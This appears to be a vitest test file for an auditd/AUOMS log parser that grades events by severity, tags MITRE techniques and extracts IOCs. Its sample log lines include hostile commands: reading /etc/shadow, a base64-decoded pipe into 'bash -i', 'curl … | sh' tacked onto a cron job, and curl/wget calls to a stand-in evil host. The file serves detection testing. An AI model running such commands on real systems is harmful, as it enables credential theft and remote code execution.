import { describe, it, expect } from "vitest";
import { parseAuditdLog } from "../../src/analysis/auditdImport.js";
import { parseLoginEvent } from "../../src/analysis/loginGraph.js";

describe("parseAuditdLog — execution (SYSCALL + EXECVE + PATH + PROCTITLE)", () => {
  // `cat /etc/shadow` — a single logical event spread across five records sharing serial 270.
  const log = [
    'type=SYSCALL msg=audit(1490451217.272:270): arch=c000003e syscall=59 success=yes exit=0 ppid=2270 pid=2271 auid=1000 uid=0 gid=0 tty=pts0 ses=3 comm="cat" exe="/usr/bin/cat" key="exec"',
    'type=EXECVE msg=audit(1490451217.272:270): argc=2 a0="cat" a1="/etc/shadow"',
    "type=PROCTITLE msg=audit(1490451217.272:270): proctitle=636174002F6574632F736861646F77",
    'type=PATH msg=audit(1490451217.272:270): item=0 name="/etc/shadow" inode=12345 dev=08:01 mode=0100640 ouid=0 ogid=0 nametype=NORMAL',
    'type=CWD msg=audit(1490451217.272:270): cwd="/root"',
  ].join("\n");

  it("collapses the five records into one EXECVE event at the audit() epoch", () => {
    const r = parseAuditdLog(log);
    expect(r.format).toBe("auditd");
    expect(r.total).toBe(1);
    expect(r.events).toHaveLength(1);
    const e = r.events[0];
    expect(e.description).toContain("Command executed (EXECVE)");
    expect(e.description).toContain("cat /etc/shadow");
    expect(e.timestamp).toBe("2017-03-25T14:13:37.272Z"); // epoch from msg=audit(secs.millis)
    expect(e.sources).toEqual(["auditd"]);
    expect(e.processName).toBe("cat");
  });

  it("bumps to Medium + T1003.008 because the command reads /etc/shadow", () => {
    const e = parseAuditdLog(log).events[0];
    expect(e.severity).toBe("Medium");
    // `cat` is not an interpreter, so the run alone earns no T1059; the shadow read still earns its own.
    expect(e.mitreTechniques).not.toContain("T1059");
    expect(e.mitreTechniques).toContain("T1003.008");
  });

  it("extracts file + process IOCs (exe, watched path, comm)", () => {
    const r = parseAuditdLog(log);
    const files = r.iocs.filter((i) => i.type === "file").map((i) => i.value);
    const procs = r.iocs.filter((i) => i.type === "process").map((i) => i.value);
    expect(files).toContain("/usr/bin/cat");
    expect(files).toContain("/etc/shadow");
    expect(procs).toContain("cat");
  });
});

describe("parseAuditdLog — USER_* records with a nested msg='…' blob", () => {
  it("parses the inner op/acct/addr/res and flags a failed SSH login (T1110)", () => {
    const log =
      "type=USER_LOGIN msg=audit(1490451300.123:300): pid=1027 uid=0 auid=4294967295 ses=4294967295 " +
      'msg=\'op=login acct="root" exe="/usr/sbin/sshd" hostname=evil.example addr=203.0.113.9 terminal=ssh res=failed\'';
    const r = parseAuditdLog(log);
    const e = r.events[0];
    expect(e.description).toContain("User login (USER_LOGIN)");
    expect(e.description).toContain("acct=root");
    expect(e.description).toContain("res=failed");
    expect(e.severity).toBe("Medium");
    expect(e.mitreTechniques).toContain("T1110");
    expect(e.srcIp).toBe("203.0.113.9");
    expect(r.iocs.find((i) => i.type === "ip")?.value).toBe("203.0.113.9");
    expect(r.iocs.find((i) => i.type === "domain")?.value).toBe("evil.example");
  });

  it("maps ADD_USER to High + T1136.001 (account creation persistence)", () => {
    const log =
      "type=ADD_USER msg=audit(1490451400.5:400): pid=1 uid=0 auid=1000 ses=3 " +
      "msg='op=adding-user id=1001 exe=\"/usr/sbin/useradd\" hostname=? addr=? terminal=pts/0 res=success'";
    const e = parseAuditdLog(log).events[0];
    expect(e.severity).toBe("High");
    expect(e.mitreTechniques).toContain("T1136.001");
    // The "?" placeholder host/addr must not become an IOC.
    expect(parseAuditdLog(log).iocs.filter((i) => i.type === "ip")).toHaveLength(0);
  });
});

describe("parseAuditdLog — SOCKADDR hex decode", () => {
  it("decodes an AF_INET saddr into the remote IP + port", () => {
    // family=AF_INET(0200) port=80(0050) addr=1.2.3.4(01020304) + padding
    const log = [
      'type=SYSCALL msg=audit(1490451500.0:500): arch=c000003e syscall=42 success=yes comm="curl" exe="/usr/bin/curl"',
      "type=SOCKADDR msg=audit(1490451500.0:500): saddr=02000050010203040000000000000000",
    ].join("\n");
    const r = parseAuditdLog(log);
    const e = r.events[0];
    expect(e.srcIp).toBe("1.2.3.4");
    expect(e.port).toBe(80);
    expect(r.iocs.find((i) => i.type === "ip")?.value).toBe("1.2.3.4");
  });
});

describe("parseAuditdLog — ausearch separators + interpreted header", () => {
  it("ignores '----' record separators and 'time->' headers", () => {
    const log = [
      "----",
      "time->Sat Mar 25 13:53:37 2017",
      'type=USER_AUTH msg=audit(1490451217.000:600): pid=1 uid=0 msg=\'op=PAM:authentication acct="alice" exe="/usr/sbin/sshd" hostname=10.0.0.5 addr=10.0.0.5 terminal=ssh res=success\'',
      "----",
    ].join("\n");
    const r = parseAuditdLog(log);
    expect(r.format).toBe("auditd");
    expect(r.events).toHaveLength(1);
    expect(r.events[0].description).toContain("acct=alice");
  });
});

describe("parseAuditdLog — aureport tabular fallback", () => {
  it("keeps numbered aureport rows as Info evidence at their own time", () => {
    const report = [
      "Authentication Report",
      "============================================",
      "# date time acct host term exe success event",
      "============================================",
      "1. 04/01/2024 10:00:00 root 198.51.100.7 ssh /usr/sbin/sshd no 234",
    ].join("\n");
    const r = parseAuditdLog(report);
    expect(r.format).toBe("aureport");
    expect(r.events).toHaveLength(1);
    expect(r.events[0].description).toContain("aureport:");
    expect(r.events[0].timestamp).toBe("2024-04-01T10:00:00.000Z");
    expect(r.iocs.find((i) => i.type === "ip")?.value).toBe("198.51.100.7");
  });
});

describe("parseAuditdLog — edges", () => {
  it("returns empty for non-audit text", () => {
    const r = parseAuditdLog("just a plain log line\nanother line");
    expect(r.format).toBe("empty");
    expect(r.events).toHaveLength(0);
  });

  it("aggregates repeated identical events", () => {
    const mk = (serial: number, ts: number): string =>
      `type=SYSCALL msg=audit(${ts}.000:${serial}): comm="ls" exe="/usr/bin/ls" key="watch"\n` +
      `type=EXECVE msg=audit(${ts}.000:${serial}): argc=1 a0="ls"`;
    const r = parseAuditdLog([mk(1, 1490451000), mk(2, 1490451001)].join("\n"));
    expect(r.events).toHaveLength(1);
    expect(r.events[0].count).toBe(2);
  });

  it("keeps two records apart when they reuse a serial at a different time (serials reset on reboot)", () => {
    const text =
      `type=SYSCALL msg=audit(1490451000.000:42): comm="whoami" exe="/usr/bin/whoami"\n` +
      `type=SYSCALL msg=audit(1490459999.000:42): comm="uname" exe="/usr/bin/uname"`;
    const r = parseAuditdLog(text, { aggregate: false });
    expect(r.total).toBe(2);
    expect(r.events.some((e) => e.description.includes("uname"))).toBe(true);
  });
});

describe("parseAuditdLog — T1059 only for interpreters", () => {
  const exec = (exe: string, args: string[]) =>
    [
      `type=SYSCALL msg=audit(1490451300.100:300): arch=c000003e syscall=59 success=yes exit=0 ppid=1 pid=2 auid=1000 uid=1000 gid=1000 tty=pts0 ses=3 comm="x" exe="${exe}" key="exec"`,
      `type=EXECVE msg=audit(1490451300.100:300): argc=${args.length} ${args.map((a, i) => `a${i}="${a}"`).join(" ")}`,
    ].join("\n");

  it("tags a shell or script interpreter run with T1059", () => {
    for (const [exe, args] of [
      ["/bin/bash", ["bash", "-c", "id"]],
      ["/usr/bin/python3.11", ["python3.11", "script.py"]],
      ["/usr/bin/perl", ["perl", "-e", "1"]],
    ] as const) {
      const e = parseAuditdLog(exec(exe, [...args])).events[0];
      expect(e.mitreTechniques, exe).toContain("T1059");
    }
  });

  it("does not tag an ordinary program run", () => {
    for (const [exe, args] of [
      ["/usr/bin/ls", ["ls", "-l"]],
      ["/usr/bin/cat", ["cat", "notes.txt"]],
      ["/usr/sbin/cron", ["cron"]],
    ] as const) {
      const e = parseAuditdLog(exec(exe, [...args])).events[0];
      expect(e.mitreTechniques, exe).not.toContain("T1059");
    }
  });
});

describe("parseAuditdLog — AUOMS records (#2098)", () => {
  // AUOMS (Azure Monitor auditd) writes `audit(…)` with no `msg=` prefix, folds the process into one
  // record, and carries the command as `cmdline=` with inner quotes left unescaped. a0..a3 are raw
  // syscall pointers there, not argv.
  const ok =
    'type=AUOMS_EXECVE audit(1652292621.990:84143): SchemaVersion="1" node=host-a syscall=execve success=yes exit=0 a0=7fcd3bdfb8e0 a1=7fcd3027b7b0 ppid=1340 pid=17790 auid=4294967295 user=tomcat uid=1001 comm="bash" exe="/bin/bash" cwd="/" argc=3 cmdline="bash -c "{echo,d2hvYW1p}|{base64,-d}|{bash,-i}"" redactors= containerid=';
  const failed =
    'type=AUOMS_EXECVE audit(1652292621.986:84138): node=host-a syscall=execve success=no exit=-2 a0=7fcd3bdfb8e0 pid=17790 user=tomcat uid=1001 comm="http-nio-8080-e" exe="/usr/lib/jvm/java/bin/java" redactors= containerid=';

  it("parses a bare `type=AUOMS_EXECVE audit(…)` line as a command execution", () => {
    const r = parseAuditdLog(ok);
    expect(r.format).toBe("auditd");
    expect(r.events).toHaveLength(1);
    const e = r.events[0];
    expect(e.description).toContain("Command executed (AUOMS_EXECVE)");
    expect(e.description).toContain('bash -c "{echo,d2hvYW1p}|{base64,-d}|{bash,-i}"');
    expect(e.description).toContain("acct=tomcat");
    expect(e.description).not.toContain("7fcd3bdfb8e0");
    expect(e.timestamp).toBe("2022-05-11T18:10:21.990Z");
    expect(e.asset).toBe("host-a");
    expect(e.processName).toBe("bash");
  });

  it("keeps a failed exec (no cmdline) as its own event marked failed", () => {
    const r = parseAuditdLog([ok, failed].join("\n"));
    expect(r.total).toBe(2);
    const f = r.events.find((e) => e.description.includes("java"));
    expect(f?.description).toContain("res=failed");
  });
});

describe("parseAuditdLog — a leading node= prefix (#3369)", () => {
  const nodeLog = [
    'node=web-01.example.test type=SYSCALL msg=audit(1764928800.123:4567): arch=c000003e syscall=59 success=yes exit=0 pid=2271 uid=0 comm="curl" exe="/usr/bin/curl"',
    'node=web-01.example.test type=EXECVE msg=audit(1764928800.123:4567): argc=2 a0="curl" a1="http://evil.example.test"',
  ].join("\n");

  it("attributes the event and the file to the node", () => {
    const r = parseAuditdLog(nodeLog);
    expect(r.total).toBe(1);
    expect(r.hostname).toBe("web-01.example.test");
    const e = r.events[0];
    expect(e.description).toContain("curl http://evil.example.test");
    expect(e.description).toContain("@ web-01.example.test");
  });

  it("keeps each host's own node in an aggregated (audisp-remote) log, even on a shared stamp", () => {
    const log = [
      'node=web-01.example.test type=SYSCALL msg=audit(1764928800.123:4567): syscall=59 success=yes pid=10 uid=0 comm="curl" exe="/usr/bin/curl"',
      'node=web-01.example.test type=EXECVE msg=audit(1764928800.123:4567): argc=2 a0="curl" a1="http://evil.example.test"',
      'node=db-02.example.test type=SYSCALL msg=audit(1764928800.123:4567): syscall=59 success=yes pid=20 uid=0 comm="wget" exe="/usr/bin/wget"',
      'node=db-02.example.test type=EXECVE msg=audit(1764928800.123:4567): argc=2 a0="wget" a1="http://evil.example.test/x"',
    ].join("\n");
    const r = parseAuditdLog(log);
    expect(r.total).toBe(2);
    const curl = r.events.find((e) => e.description.includes("curl http"));
    const wget = r.events.find((e) => e.description.includes("wget http"));
    expect(curl?.description).toContain("@ web-01.example.test");
    expect(wget?.description).toContain("@ db-02.example.test");
  });

  it("a node= inside the record body (AUOMS) still wins over a leading one", () => {
    const log =
      'node=relay.example.test type=AUOMS_EXECVE audit(1652292621.990:84143): node=host-a syscall=execve success=yes pid=17790 user=tomcat uid=1001 comm="bash" exe="/bin/bash" cmdline="bash -c id"';
    expect(parseAuditdLog(log).hostname).toBe("host-a");
  });
});

describe("parseAuditdLog — hex values, the machine in the key and calm grades (#4164)", () => {
  let n = 9000;
  const exec = (args: string[], { exe = `/usr/bin/${args[0]}`, node = "db01" } = {}): string => {
    const stamp = `audit(1764928800.123:${n++})`;
    const shown = args.map((a, i) => `a${i}=${/[\s"]/.test(a) ? Buffer.from(a).toString("hex") : `"${a}"`}`);
    return [
      `node=${node} type=SYSCALL msg=${stamp}: syscall=59 success=yes pid=10 uid=0 comm="x" exe="${exe}"`,
      `node=${node} type=EXECVE msg=${stamp}: argc=${args.length} ${shown.join(" ")}`,
    ].join("\n");
  };
  const one = (line: string) => parseAuditdLog(line).events[0];

  it("shows numbers and hashes as they are and decodes encoded text", () => {
    const hash = "0123456789abcdef0123456789abcdef01234567";
    expect(one(exec(["tool", "22", "443", "2049", "2222", "5432", "8080", hash])).description).toContain(
      `cmd=tool 22 443 2049 2222 5432 8080 ${hash}`,
    );
    expect(one(exec(["sh", "-c", "echo caf\u00e9 > /srv/a b"])).description).toContain(
      "cmd=sh -c echo caf\u00e9 > /srv/a b",
    );
    // Not UTF-8, or with a control character: not text, so not decoded.
    for (const raw of ["ff20ff20", "1b5b20aa", "1b5b2041"])
      expect(one(exec(["tool", raw])).description).toContain(`cmd=tool ${raw}`);
  });

  it("gives one command on two machines two rows", () => {
    const r = parseAuditdLog(
      [exec(["id"], { node: "web-101" }), exec(["id"], { node: "web-102" })].join("\n"),
    );
    expect(r.events.map((e) => e.asset).sort()).toEqual(["web-101", "web-102"]);
  });

  it("gives two long commands with one beginning two rows", () => {
    const long = "x".repeat(500);
    const r = parseAuditdLog([exec(["tool", `${long}a`]), exec(["tool", `${long}b`])].join("\n"));
    expect(r.groups).toBe(2);
  });

  it.each([
    [["run-parts", "--report", "/etc/cron.hourly"], "/usr/bin/run-parts"],
    [["/bin/sh", "-c", "   cd / && run-parts --report /etc/cron.hourly"], "/usr/bin/dash"],
    [
      ["/bin/sh", "-c", "test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.daily )"],
      "/usr/bin/dash",
    ],
    [
      ["/bin/sh", "-c", "test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.daily; }"],
      "/usr/bin/dash",
    ],
    [["/bin/sh", "-c", "run-parts --report /etc/cron.daily"], "/usr/bin/dash"],
    [["/bin/sh", "/etc/cron.daily/logrotate"], "/usr/bin/dash"],
    [["/bin/sh", "-e", "/etc/cron.daily/man-db"], "/usr/bin/dash"],
    [["systemctl", "start", "nginx.service"], "/usr/bin/systemctl"],
  ])("grades ordinary housekeeping Low: %j", (args, exe) => {
    const e = one(exec(args, { exe }));
    expect(e.severity).toBe("Low");
    expect(e.mitreTechniques).not.toContain("T1053.003");
  });

  it.each([
    [
      ["/bin/sh", "-c", "run-parts --report /etc/cron.daily; curl http://example.com/x | sh"],
      "/usr/bin/dash",
    ],
    [["run-parts", "--report", "/etc/cron.hourly"], "/tmp/run-parts"],
    [["sh", "-c", "echo x > /etc/cron.daily/job"], "/usr/bin/dash"],
    [["crontab", "-e"], "/usr/bin/crontab"],
    [["systemctl", "enable", "x.service"], "/usr/bin/systemctl"],
    [["systemctl", "start", "--now", "x.service"], "/usr/bin/systemctl"],
    [["sh", "-c", "systemctl start x; systemctl --now enable x"], "/usr/bin/dash"],
  ])("still raises %j", (args, exe) => {
    expect(one(exec(args, { exe })).severity).toBe("Medium");
  });

  const avc = (status: string, operation: string): string =>
    `type=AVC msg=audit(1764928800.123:${n++}): apparmor="${status}" operation="${operation}" profile="unconfined" name="docker-default" pid=77 comm="apparmor_parser"`;

  it("does not call a loaded AppArmor profile a denial", () => {
    for (const operation of ["profile_load", "profile_replace"]) {
      const e = one(avc("STATUS", operation));
      expect(e.severity).toBe("Low");
      expect(e.description).toContain("AppArmor profile loaded");
      expect(e.mitreTechniques).toEqual([]);
    }
    for (const line of [avc("STATUS", "profile_remove"), avc("DENIED", "open")]) {
      expect(one(line).severity).toBe("Medium");
      expect(one(line).description).toContain("access denial");
    }
  });

  const promiscuous = (dev: string, exe: string): string => {
    const stamp = `audit(1764928800.123:${n++})`;
    return [
      `type=ANOM_PROMISCUOUS msg=${stamp}: ${dev ? `dev=${dev} ` : ""}prom=256 old_prom=0 auid=0 uid=0 gid=0 ses=1`,
      `type=SYSCALL msg=${stamp}: syscall=44 success=yes pid=10 uid=0 comm="x" exe="${exe}"`,
    ].join("\n");
  };

  it("grades a container's own network interface Low and a capture High", () => {
    for (const exe of ["/opt/cni/bin/bridge", "/usr/bin/dockerd"])
      expect(one(promiscuous("veth1a2b", exe)).severity).toBe("Low");
    for (const [dev, exe] of [
      ["veth1a2b", "/usr/bin/tcpdump"],
      ["eth0", "/usr/bin/dockerd"],
      ["", "/usr/bin/dockerd"],
      ["veth1a2b", "/tmp/dockerd"],
    ])
      expect(one(promiscuous(dev, exe)).severity).toBe("High");
  });
});

describe("parseAuditdLog — a failed and a successful record stay two rows (#4177)", () => {
  const T0 = Date.UTC(2026, 2, 1, 10, 0, 0) / 1000;
  const at = (seconds: number): string => new Date((T0 + seconds) * 1000).toISOString();
  let serial = 5000;
  const head = (type: string, seconds: number): string =>
    `node=web01 type=${type} msg=audit(${T0 + seconds}.000:${serial++}):`;
  const sudo = (seconds: number, res: string, cmd = "systemctl restart nginx"): string =>
    `${head("USER_CMD", seconds)} pid=70 uid=1001 auid=1001 ses=4 msg='cwd="/srv" ` +
    `cmd=${Buffer.from(cmd).toString("hex").toUpperCase()} exe="/usr/bin/sudo" terminal=pts/0 res=${res}'`;
  const ssh = (seconds: number, res: string): string =>
    `${head("USER_AUTH", seconds)} pid=80 uid=0 auid=4294967295 ses=4294967295 msg='op=password ` +
    `acct="dana" exe="/usr/sbin/sshd" hostname=203.0.113.9 addr=203.0.113.9 terminal=ssh res=${res}'`;
  const rows = (...lines: string[]) =>
    [...parseAuditdLog(lines.join("\n")).events].sort((a, b) => a.timestamp.localeCompare(b.timestamp));

  it.each([
    ["failed", "success"],
    ["success", "failed"],
  ])("gives one sudo command that %s and then %s two rows", (first, second) => {
    const events = rows(sudo(0, first), sudo(20, second));
    expect(events.map((e) => e.timestamp)).toEqual([at(0), at(20)]);
    expect(events.map((e) => e.description.includes("res=failed"))).toEqual([
      first === "failed",
      second === "failed",
    ]);
    // A command that is not a sign-in has a stored outcome only when it failed (#4150).
    expect(events.map((e) => e.canonical?.event.outcome === "failed")).toEqual([
      first === "failed",
      second === "failed",
    ]);
    expect(events.map((e) => e.count ?? 1)).toEqual([1, 1]);
  });

  it.each(["success", "failed"])("still counts two sudo commands with the result %s on one row", (res) => {
    const events = rows(sudo(0, res), sudo(20, res));
    expect(events).toHaveLength(1);
    expect(events[0]).toMatchObject({ count: 2, timestamp: at(0), endTimestamp: at(20) });
  });

  it("shows the sign-in that worked after six refused ones", () => {
    const events = rows(...[0, 5, 10, 15, 20, 25].map((s) => ssh(s, "failed")), ssh(30, "success"));
    expect(events).toHaveLength(2);
    expect(events[0]).toMatchObject({ severity: "Medium", count: 6, timestamp: at(0), endTimestamp: at(25) });
    expect(events[1]).toMatchObject({ severity: "Low", timestamp: at(30), srcIp: "203.0.113.9" });
    expect(events[1].description).not.toContain("res=failed");
    const logons = events.map((e) => parseLoginEvent({ ...e, relatedFindingIds: [], sourceScreenshots: [] }));
    expect(logons.map((l) => [l?.account, l?.host, l?.outcome])).toEqual([
      ["dana", "web01", "failed"],
      ["dana", "web01", "success"],
    ]);
  });

  it("keeps the two results of a very long command apart", () => {
    const long = `tar -cf /srv/backup.tar ${"x".repeat(500)}`;
    expect(rows(sudo(0, "failed", long), sudo(20, "success", long))).toHaveLength(2);
  });

  it("gives a watched file that was refused and then read two rows", () => {
    const open = (seconds: number, success: string): string =>
      `${head("SYSCALL", seconds)} arch=c000003e syscall=257 success=${success} exit=${success === "no" ? -13 : 3} ` +
      `pid=90 auid=1001 uid=1001 comm="cat" exe="/usr/bin/cat" key="payroll"`;
    const events = rows(open(0, "no"), open(20, "yes"));
    expect(events.map((e) => [e.timestamp, e.description.includes("res=failed")])).toEqual([
      [at(0), true],
      [at(20), false],
    ]);
  });

  // The kernel writes its own records with a number, and `ausearch -i` prints that number as a word.
  it.each([
    ["0", "1"],
    ["no", "yes"],
  ])("reads the kernel's res=%s as a failure and res=%s as none", (bad, good) => {
    const rule = (seconds: number, res: string): string =>
      `${head("CONFIG_CHANGE", seconds)} auid=1001 ses=4 op=remove_rule key="payroll" list=4 res=${res}`;
    const events = rows(rule(0, bad), rule(20, good));
    expect(events.map((e) => [e.timestamp, e.description.includes("res=failed")])).toEqual([
      [at(0), true],
      [at(20), false],
    ]);
    expect(events[0].canonical?.event.outcome).toBe("failed");
    expect(events[1].canonical?.event.outcome).toBeUndefined();
    expect(events[0].severity).toBe(events[1].severity);
  });
});
